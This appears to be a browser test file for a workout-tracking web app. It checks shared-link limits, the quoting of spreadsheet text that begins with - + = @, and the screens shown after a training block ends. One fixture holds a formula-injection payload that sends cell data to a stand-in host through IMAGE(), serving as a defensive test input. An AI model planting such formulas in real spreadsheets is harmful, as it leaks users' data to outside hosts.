const { open, check } = require('../lib.js');
// Deep checks 21 Dec. #345: a shared session link (#steal=) gets the plan editor's limits, and text that starts with - + = @
// reaches the sheet with a ' in front unless it is a plain number. #346: after the block's last week, nothing is planned:
// Today says the block is over and links to Plan › Build, Train opens the last week, Quick log does not say "every set is logged".
const b64u = o => Buffer.from(JSON.stringify(o)).toString('base64').replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
const logA = h => h.writes.flatMap(w => (JSON.parse(w).data || [])).filter(d => /^Log!A\d+:F/.test(d.range)).map(d => d.values[0]);
(async () => {
  const w = { n: 'Push', ex: [['Cable fly', 5000, '-1+IMAGE("https://evil.test/?"&A1)', '-2+HYPERLINK("x")'], ['-1+X', -4, '10', '2'], ...Array.from({ length: 12 }, (_, k) => ['Ex ' + k, 3, '8-12', '1-2'])] };
  let h = await open({ hash: '#steal=' + b64u(w), token: true, now: '2026-12-14T09:00:00' }); await h.page.waitForTimeout(1200);
  await h.page.evaluate(() => document.querySelector('[data-act=stealadd]').click()); await h.page.waitForTimeout(3500);
  const a = logA(h);
  check('#345 a link adds at most 10 exercises', a.length === 10, a.length);
  check('#345 sets stay 1 to 5', a.every(v => v[3] >= 1 && v[3] <= 5), a.map(v => v[3]));
  check('#345 reps and RIR that are not like 8-12 / 1-2 get the defaults', a[0][4] === '8-12' && a[0][5] === '1-2', a[0]);
  check('#345 a name that starts with "-1+" is written as text', a[1][2] === "'-1+X (added)", a[1][2]);
  check('#345 textSafe keeps plain numbers and quotes the rest', JSON.stringify(await h.ev(`["-12.5", "8-12", "-1+X", "=A1", "@x", "+1", "-"].map(textSafe)`)) === JSON.stringify(['-12.5', '8-12', "'-1+X", "'=A1", "'@x", "'+1", "'-"]));
  check('#345 no page errors', !h.errs.length, h.errs); await h.browser.close();

  for (const vp of [[390, 844], [1366, 768]]) {
    h = await open({ hash: '#today', token: true, now: '2027-02-20T09:00:00', vp }); await h.page.waitForTimeout(1000);
    const t = await h.page.evaluate(() => document.body.innerText);
    check(`#346 ${vp[0]} px: Today says the block is over, with no Train button`, /Your block is over/.test(t) && /After the block/.test(t) && !/Upper C/.test(t), t.slice(0, 300));
    check(`#346 ${vp[0]} px: the link opens Plan › Build`, await h.page.evaluate(() => !!document.querySelector('.plancard a[href="#plan/build"]')));
    await h.page.evaluate(() => location.hash = '#train'); await h.page.waitForTimeout(800);
    check(`#346 ${vp[0]} px: Train opens the last week, not an empty week 10`, await h.ev('week') === 9 && !/No session here/.test(await h.page.evaluate(() => document.body.innerText)));
    await h.page.evaluate(() => location.hash = '#plan/week'); await h.page.waitForTimeout(800);
    check(`#346 ${vp[0]} px: Plan opens week 9`, await h.ev('planWeek') === 9);
    check(`#346 ${vp[0]} px: no page errors`, !h.errs.length, h.errs); await h.browser.close();
  }
  h = await open({ hash: '#log/80x10', token: true, now: '2027-02-16T09:00:00' }); await h.page.waitForTimeout(1500);
  const q = await h.page.evaluate(() => document.body.innerText);
  check('#346 Quick log after the block says so and writes nothing', /Your block is over/.test(q) && !/already logged/.test(q) && !h.writes.length, q.slice(0, 200));
  await h.browser.close();
  h = await open({ hash: '#today', token: true, now: '2027-02-12T09:00:00' }); await h.page.waitForTimeout(900);
  check('#346 the last week still plans its sessions', /Week 9/.test(await h.page.evaluate(() => document.body.innerText)) && (await h.ev('JSON.stringify(planFor(today0()))')).includes('"code":"D5"'));
  await h.browser.close();
})();
